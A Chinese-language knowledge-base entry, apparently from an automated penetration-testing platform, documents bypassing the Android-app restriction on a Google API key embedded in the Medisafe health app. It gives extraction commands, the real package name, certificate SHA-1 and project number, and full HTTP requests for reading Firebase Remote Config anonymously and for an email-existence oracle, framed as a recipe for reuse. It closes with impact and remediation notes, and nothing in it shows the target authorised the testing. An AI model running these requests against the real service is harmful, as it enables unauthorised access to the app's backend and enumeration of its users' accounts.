# Medisafe Android APK 内置 Google API Key：Android 应用限制可绕过

> 通用手法、完整签名块解析脚本与错误码判读表见 **KB 516**
> （`google-api-key-android-应用-限制绕过-从-apk-取包名-签名证书-sha-1-直接满足-x-a`）。
> 本条只记 Medisafe 目标的实测取值、判据与阴性边界，复用时两篇一起看。
> 本文 Key 已脱敏，复现时按第 2 节从目标 APK 现场提取。

## 0. 一句话结论

Medisafe Android 9.52.1 在 `resources.arsc` 明文内置 Google API Key（project
`525055916312` / `themedisafeproject`），且只配置了「Android 应用」限制（包名 + 签名证书 SHA-1）。
这两个要素都能从**同一个公开 APK** 里提取，补 `X-Android-Package` / `X-Android-Cert` 两个头后：

- `getProjectConfig` 从 `403 API_KEY_ANDROID_APP_BLOCKED` → `200`（Key 恢复为项目凭据）；
- 可匿名全量读取 Firebase Remote Config（44 条功能开关，`templateVersion=579`）；
- Identity Toolkit 未被 key 级白名单挡住，构成「邮箱是否在 Firebase 注册」的**存在性 oracle**。

但**数据面未突破**：RTDB 停用、Firestore 未启用、Storage 禁列举、邮箱密码注册/登录关闭，
没有取得用户资料或手机号。报告里必须把「Key 有效 + 限制可绕 + 配置可读」与「读到了用户数据」分开写。

## 1. 前置条件

- 持有 Medisafe Android 9.52.1 APK（应用商店/第三方镜像公开获取即可，无需脱壳；本例 80,201,235B）。
- 出网可达 `*.googleapis.com`。**注意**：本环境平台代理对 googleapis 返回 `000`，
  必须 `curl --noproxy '*'` 直连，或 python `requests(trust_env=False, verify=False)`；
  否则连接层失败会被误判成 Key 失效。
- 无需任何 Google 账号、OAuth、登录态。全程只读（唯一写操作是 Remote Config fetch 无副作用；
  不要打 Firebase Installations，那会在项目里留安装记录）。

## 2. 从 APK 取「三件套」

```bash
# 2.1 Key：解包后读 resources.arsc 的 string 池（不要只 grep dex，本例在资源里）
python -m zipfile -e medisafe_9.52.1.apk out/
#   在 out/resources.arsc 中搜字符串 google_api_key / AIza 前缀的 39 字符
python -c "import re;print(sorted(set(re.findall(rb'AIza[0-9A-Za-z_\-]{35}',open('out/resources.arsc','rb').read()))))"
#   → <GOOGLE_API_KEY_REDACTED>（35 字符 suffix；入库不留原值）

# 2.2 包名
#   resources.arsc 的 package 名 / AndroidManifest.xml
#   → com.medisafe.android.client

# 2.3 签名证书 SHA-1（APK Signing Block v2）
#   脚本用 KB 516 第 2.3 节的 apksig_sha1.py（关键：块尾 = EOCD+16 处的 CD offset，不是 EOCD 本身）
python apksig_sha1.py medisafe_9.52.1.apk
#   → v2   cert len 593 SHA1 8340CC467C0055E63C386AFAA8FDF2C685D91BE0
#   → v3.1 cert len 593 SHA1 8340CC467C0055E63C386AFAA8FDF2C685D91BE0（一致）
```

请求头格式：`X-Android-Cert` 用 **SHA-1 大写、无冒号**；`X-Android-Package` 为完整包名。
限制校验只认**叶证书**（证书链有多条时别取错）。

后续所有请求统一带头：

```
X-Android-Package: com.medisafe.android.client
X-Android-Cert: 8340CC467C0055E63C386AFAA8FDF2C685D91BE0
```

## 3. 验证链（按顺序打，先证伪再证成）

### 3.1 阴性对照：不带 Android 头（证明 Key 确实配了应用限制）

```http
GET /identitytoolkit/v3/relyingparty/getProjectConfig?key=<GOOGLE_API_KEY> HTTP/1.1
Host: www.googleapis.com
```

期望：

```json
403 {"error":{"status":"PERMISSION_DENIED","details":[{"reason":"API_KEY_ANDROID_APP_BLOCKED",
 "metadata":{"androidPackage":"<empty>","service":"identitytoolkit.googleapis.com",
 "consumer":"projects/525055916312"}}]}}
```

- `metadata.androidPackage="<empty>"` = 服务端认为请求没带包名 → 确实是「Android 应用」限制。
- `metadata.consumer=projects/525055916312` = 顺带拿到项目号。

### 3.2 补头：限制被公开信息满足

```http
GET /identitytoolkit/v3/relyingparty/getProjectConfig?key=<GOOGLE_API_KEY> HTTP/1.1
Host: www.googleapis.com
X-Android-Package: com.medisafe.android.client
X-Android-Cert: 8340CC467C0055E63C386AFAA8FDF2C685D91BE0
```

实测 200：

```json
{"projectId":"525055916312","authorizedDomains":["localhost","themedisafeproject.firebaseapp.com"]}
```

**判据**：错误从 `API_KEY_ANDROID_APP_BLOCKED` 变为 200（或方法级错误）
= 限制已被公开信息满足，Key 已是可用项目凭据。
若不带任何头也 200，说明根本没配应用限制，「绕过」结论不成立。

### 3.3 匿名全量读 Remote Config

```http
POST /v1/projects/525055916312/namespaces/firebase:fetch?key=<GOOGLE_API_KEY> HTTP/1.1
Host: firebaseremoteconfig.googleapis.com
Content-Type: application/json
X-Android-Package: com.medisafe.android.client
X-Android-Cert: 8340CC467C0055E63C386AFAA8FDF2C685D91BE0

{"appInstanceId":"artex-probe-48913","appId":"1:525055916312:android:ebed153c19090ec6"}
```

实测 200：`entries` 共 **44 条**、`templateVersion=579`，例如
`allowHealthRecords`、`enable_chp_experiment`、`premium_server_sync_hours` 等功能开关。
`appInstanceId` 任意非空串即可，服务端不校验。

### 3.4 账号存在性 oracle（Identity Toolkit 未被 key 级封禁）

```http
POST /v1/accounts:sendOobCode?key=<GOOGLE_API_KEY> HTTP/1.1
Host: identitytoolkit.googleapis.com
Content-Type: application/json
X-Android-Package: com.medisafe.android.client
X-Android-Cert: 8340CC467C0055E63C386AFAA8FDF2C685D91BE0

{"requestType":"PASSWORD_RESET","email":"support@medisafe.com"}
```

实测 `400 {"error":{"message":"EMAIL_NOT_FOUND"}}`；随机邮箱同响应。
要把它变成**可用 oracle**，必须再取一个**已注册**邮箱做对照（三态：已注册 = 200/其它 code，
未注册 = `EMAIL_NOT_FOUND`），并注意限速与 `TOO_MANY_ATTEMPTS_TRY_LATER`。
`createAuthUri?identifier=<email>&continueUri=http://localhost` 同为候选通道。

### 3.5 数据面（本目标全阴性，见第 5 节）

## 4. 判据汇总

| 现象 | 含义 |
|---|---|
| 无头 403 `API_KEY_ANDROID_APP_BLOCKED`，`androidPackage="<empty>"` | Key 配了 Android 应用限制 |
| 补头后 200 / 非 `ANDROID_APP_BLOCKED` | 绕过成立（公开信息即密钥的一半） |
| `API_KEY_SERVICE_BLOCKED` | 绕过成立，但该 API 不在 Key 白名单（换服务继续） |
| `SERVICE_DISABLED` | 白名单放行但项目未启用该服务 |
| Remote Config 200 + entries | 未授权读配置成立 |
| `EMAIL_NOT_FOUND` vs 200/其它 | 需已注册对照才能算 oracle |
| 423 `has been deactivated` | RTDB 已停用 |
| 400 `Listing objects ... disallowed for rules_version="1"` | Storage rules 引擎可达但禁列举 |
| `OPERATION_NOT_ALLOWED` / `PASSWORD_LOGIN_DISABLED` | 该 auth provider 关闭，拿不到用户凭据 |

## 5. 本目标的阴性边界（实测，直接复用别重打）

- RTDB：`GET https://themedisafeproject.firebaseio.com/.json?key=…`
  → `423 {"error":"The Firebase database 'themedisafeproject' has been deactivated."}`
- Firestore：`GET /v1/projects/themedisafeproject/databases/(default)/documents?key=…` → 404（API 未启用）
- Storage：`GET https://firebasestorage.googleapis.com/v0/b/themedisafeproject.appspot.com/o?key=…`
  → 400 `Listing objects ... disallowed for rules_version="1"`（禁列举；已知对象键仍可直读，见其它条目）
- 邮箱密码注册：`signUp` → 400 `OPERATION_NOT_ALLOWED`
- 邮箱密码登录：`signInWithPassword` → 400 `PASSWORD_LOGIN_DISABLED`
- 结论：该 Key 路径的利用上限于「项目元信息 + 44 条远程配置 + 账号存在性 oracle」，
  **不构成用户资料/手机号读取**。

## 6. 常见失败原因

1. **代理拦 googleapis**：本环境平台代理回 000，必须 `--noproxy '*'` / `trust_env=False`；
   否则表现为连接失败，别误判成 Key 失效。
2. **证书取错**：取了中间证书或 v3 rotation 目标证书；只认叶证书，且 SHA-1 大写无冒号。
3. **签名块解析负 offset**：把 EOCD 位置当块尾。正确块尾 = `EOCD+16` 处的 CD offset（见 KB 516 脚本）。
4. **只在 dex 里找 Key**：本例 Key 在 `resources.arsc`，dex grep 可能为空。
5. **把 403 一律当"打不动"**：先分辨 `ANDROID_APP_BLOCKED` / `SERVICE_BLOCKED` / 业务层 403。
6. **oracle 只测一个邮箱**：没有「已注册 vs 未注册」差分，就不能叫存在性 oracle。
7. **误读数据面**：RTDB 423 / Firestore 404 是**阴性**，报告不能写成"读到用户数据"。

## 7. 影响与修复

- 影响：匿名读取 44 条功能开关与灰度/实验策略；可批量探测「某邮箱是否为 Medisafe Firebase 用户」
  （隐私面 oracle）；可伪造与官方一致的 Remote Config 响应（配合钓鱼/流量劫持）。
- 修复：轮换该 Key；在 Google Cloud Console 给移动端 Key 配 **API 限制白名单**
  （只保留业务真实调用的 API），不要只依赖「Android 应用」限制 —— 后者不是安全边界；
  对 identitytoolkit 的 `sendOobCode/createAuthUri` 增加人机校验与限速。

## 8. 溯源

2026-11-07，task#28 / finding 1277，ARTEX Windows 执行机：
python 3.11 + requests（`trust_env=False`、`verify=False`）+ curl 8.21（`--noproxy '*'`）；
APK 取自任务目录（80,201,235B）。静态提取脚本 `arsc_parse.py` / `apksig_sha1.py`
与全部响应原文落盘 `D:\Atrex\ARTEX\ARTEX\app\data\tasks\28\i48913`。